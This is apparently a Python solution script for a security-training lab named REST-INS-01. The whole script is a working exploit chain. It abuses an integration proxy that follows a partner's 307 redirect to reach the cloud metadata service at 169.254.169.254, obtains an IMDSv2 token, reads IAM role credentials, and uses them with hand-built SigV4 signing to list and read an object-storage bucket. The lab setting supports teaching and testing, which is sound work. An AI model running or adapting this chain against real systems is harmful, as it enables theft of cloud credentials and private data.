#!/usr/bin/env python3
"""REST-INS-01 · Proxy with a token: the mobile share sheet's integration proxy only talks to the workspace's partner
domains, but it follows the partner's redirects. Partner SSO's /continue answers 307, which keeps the method and the
custom headers, so a PUT with the token TTL header reaches the instance metadata service; the token then opens the
role credentials, and the credentials read the dead-letter export from object storage.

Standard library only. Usage:
  python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password '…'
Exit 0 once the academy shows the lab solved; non-zero when a step is refused (the patched build).
"""
from __future__ import annotations

import argparse
import datetime as dt
import hashlib
import hmac
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from xml.etree import ElementTree

LAB = "rest-ins-01-proxy-imdsv2"
BUCKET = "nexalink-hooks-dlq"
METADATA = "http://169.254.169.254"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Client:
    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.ProxyHandler({}), NoRedirect(),
                                                  urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def request(self, method: str, path: str, body: bytes | None = None, headers: dict | None = None):
        url = path if path.startswith("http") else self.base + path
        req = urllib.request.Request(url, data=body, method=method, headers=headers or {})
        try:
            with self.opener.open(req, timeout=60) as r:
                return r.status, dict(r.headers.items()), r.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers.items()), exc.read().decode("utf-8", "replace")

    def form(self, path: str, fields: dict):
        return self.request("POST", path, urllib.parse.urlencode(fields, doseq=True).encode(),
                            {"Content-Type": "application/x-www-form-urlencoded"})


def csrf_of(page: str) -> str:
    m = re.search(r'<meta name="csrf-token" content="([^"]+)"', page) or \
        re.search(r'name="csrf_token" value="([^"]+)"', page)
    if not m:
        sys.exit("no CSRF token on the page")
    return html.unescape(m.group(1))


def sign_in(app: Client, user: str, password: str) -> str:
    _s, _h, page = app.request("GET", "/login")
    status, _h, _b = app.form("/login", {"username": user, "password": password, "csrf_token": csrf_of(page)})
    if status not in (302, 303):
        sys.exit(f"sign-in failed: HTTP {status}")
    return csrf_of(app.request("GET", "/")[2])


def api_key(app: Client, csrf: str) -> str:
    """Settings → API keys shows a new key once; at the limit of 10 the old ones are revoked first."""
    for _attempt in range(2):
        status, headers, page = app.form("/settings/api-keys", {"name": "share sheet", "csrf_token": csrf})
        if status in (302, 303):
            page = app.request("GET", headers.get("Location", "/settings/api-keys"))[2]
        m = re.search(r'id="new-key">([^<]+)<', page)
        if m:
            return html.unescape(m.group(1)).strip()
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', app.request("GET", "/settings/api-keys")[2]):
            app.form(f"/settings/api-keys/{key_id}/revoke", {"csrf_token": csrf})
    sys.exit("no API key shown")


def proxy(api: Client, key: str, integration: int, method: str, path: str, headers: dict | None = None):
    payload = json.dumps({"method": method, "path": path, "headers": headers or {}, "body": ""}).encode()
    status, _h, body = api.request("POST", f"/api/v2/integrations/{integration}/proxy", payload,
                                   {"Authorization": f"Bearer {key}", "Content-Type": "application/json",
                                    "Accept": "application/json"})
    try:
        return status, json.loads(body)
    except ValueError:
        return status, {"error": {"message": body[:200]}}


def message(doc: dict) -> str:
    err = doc.get("error")
    return err.get("message", "") if isinstance(err, dict) else str(err or "")


def via_partner(target: str) -> str:
    return "/continue?to=" + urllib.parse.quote(target, safe="")


def sign(method: str, url: str, creds: dict, region: str = "eu-west-2") -> dict:
    """AWS Signature Version 4 for S3 (empty payload)."""
    parts = urllib.parse.urlsplit(url)
    now = dt.datetime.now(dt.timezone.utc)
    amz_date, day = now.strftime("%Y%m%dT%H%M%SZ"), now.strftime("%Y%m%d")
    payload_hash = hashlib.sha256(b"").hexdigest()
    headers = {"host": parts.netloc, "x-amz-content-sha256": payload_hash, "x-amz-date": amz_date}
    if creds.get("Token"):
        headers["x-amz-security-token"] = creds["Token"]
    query = "&".join(f"{urllib.parse.quote(k, safe='-_.~')}={urllib.parse.quote(v, safe='-_.~')}"
                     for k, v in sorted(urllib.parse.parse_qsl(parts.query, keep_blank_values=True)))
    signed = ";".join(sorted(headers))
    canonical = "\n".join([method, parts.path or "/", query, "".join(f"{k}:{headers[k]}\n" for k in sorted(headers)),
                           signed, payload_hash])
    scope = f"{day}/{region}/s3/aws4_request"
    to_sign = "\n".join(["AWS4-HMAC-SHA256", amz_date, scope, hashlib.sha256(canonical.encode()).hexdigest()])
    k = ("AWS4" + creds["SecretAccessKey"]).encode()
    for part in (day, region, "s3", "aws4_request"):
        k = hmac.new(k, part.encode(), hashlib.sha256).digest()
    signature = hmac.new(k, to_sign.encode(), hashlib.sha256).hexdigest()
    out = {name: value for name, value in headers.items() if name != "host"}
    out["Authorization"] = (f"AWS4-HMAC-SHA256 Credential={creds['AccessKeyId']}/{scope}, SignedHeaders={signed}, "
                            f"Signature={signature}")
    return out


def s3_get(app_url: str, path: str, creds: dict):
    url = app_url.rstrip("/") + path
    return Client(app_url).request("GET", url, headers=sign("GET", url, creds))


def newest_key(listing: str) -> str | None:
    items = []
    for el in ElementTree.fromstring(listing).iter():
        if el.tag.rsplit("}", 1)[-1] == "Contents":
            vals = {c.tag.rsplit("}", 1)[-1]: (c.text or "") for c in el}
            items.append((vals.get("LastModified", ""), vals.get("Key", "")))
    return max(items)[1] if items else None


def wait_solved(academy: str, seconds: float = 20) -> bool:
    client = Client(academy)
    deadline = time.time() + seconds
    while time.time() < deadline:
        status, _h, body = client.request("GET", f"/labs/{LAB}/status", headers={"Accept": "application/json"})
        if status == 200 and json.loads(body).get("solved"):
            return True
        time.sleep(1)
    return False


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()

    app = Client(args.app)
    csrf = sign_in(app, args.user, args.password)
    key = api_key(app, csrf)
    api = Client(args.app)                       # the API as the share sheet's token client: no browser session
    print("1. signed in and created an API key")

    _s, _h, js = app.request("GET", "/static/js/share-sheet.js")
    found = re.search(r'"/integrations/"\s*\+\s*\w+\s*\+\s*"/proxy"', js)
    print("2. the share sheet calls", "POST /api/v2/integrations/{id}/proxy" if found else "no proxy (continuing)")

    page = app.request("GET", "/integrations/connectors")[2]
    cards = re.findall(r'href="/integrations/connectors/(\d+)"><div class="card-head"><h3>([^<]+)</h3>', page)
    sso = next((int(cid) for cid, name in cards if "SSO" in name), 2)
    print(f"3. integrations: {', '.join(f'{n} = {i}' for i, n in cards)}; using Partner SSO ({sso})")

    status, doc = proxy(api, key, sso, "GET", "/.well-known/openid-configuration")
    print(f"4. proxy to the partner: HTTP {status}, upstream {doc.get('status')}")

    status, doc = proxy(api, key, sso, "GET", via_partner(f"{METADATA}/latest/meta-data/iam/security-credentials/"))
    print(f"5. through Partner SSO's redirect without a token: HTTP {status}, upstream {doc.get('status')} "
          f"{message(doc)}".rstrip())

    status, doc = proxy(api, key, sso, "PUT", via_partner(f"{METADATA}/latest/api/token"),
                        {"X-aws-ec2-metadata-token-ttl-seconds": "21600"})
    token = (doc.get("body") or "").strip()
    if status != 200 or doc.get("status") != 200 or not token:
        print(f"6. the token request was refused: HTTP {status} {message(doc)}")
        return 1
    print(f"6. PUT through the 307 kept the TTL header: token {token[:6]}… ({len(token)} chars)")

    hdr = {"X-aws-ec2-metadata-token": token}
    status, doc = proxy(api, key, sso, "GET", via_partner(f"{METADATA}/latest/meta-data/iam/security-credentials/"), hdr)
    role = (doc.get("body") or "").strip().splitlines()[0] if doc.get("body") else ""
    if status != 200 or doc.get("status") != 200 or not role:
        print(f"7. no role listed: HTTP {status} {message(doc)}")
        return 1
    print(f"7. role: {role}")

    status, doc = proxy(api, key, sso, "GET",
                        via_partner(f"{METADATA}/latest/meta-data/iam/security-credentials/{role}"), hdr)
    try:
        creds = json.loads(doc.get("body") or "")
    except ValueError:
        creds = {}
    if not creds.get("AccessKeyId"):
        print(f"8. no credentials: HTTP {status} {message(doc)}")
        return 1
    print(f"8. credentials for {role}: {creds['AccessKeyId']}")

    status, _h, listing = s3_get(args.app, f"/storage/{BUCKET}?list-type=2", creds)
    newest = newest_key(listing) if status == 200 else None
    if not newest:
        print(f"9. listing {BUCKET} failed: HTTP {status}")
        return 1
    status, _h, body = s3_get(args.app, f"/storage/{BUCKET}/{urllib.parse.quote(newest)}", creds)
    if status != 200:
        print(f"9. reading {newest} failed: HTTP {status}")
        return 1
    print(f"9. read s3://{BUCKET}/{newest} ({len(body)} bytes): {body.splitlines()[0][:100] if body else ''}")

    if wait_solved(args.academy):
        print("solved")
        return 0
    print("the academy did not record a solve")
    return 1


if __name__ == "__main__":
    sys.exit(main())
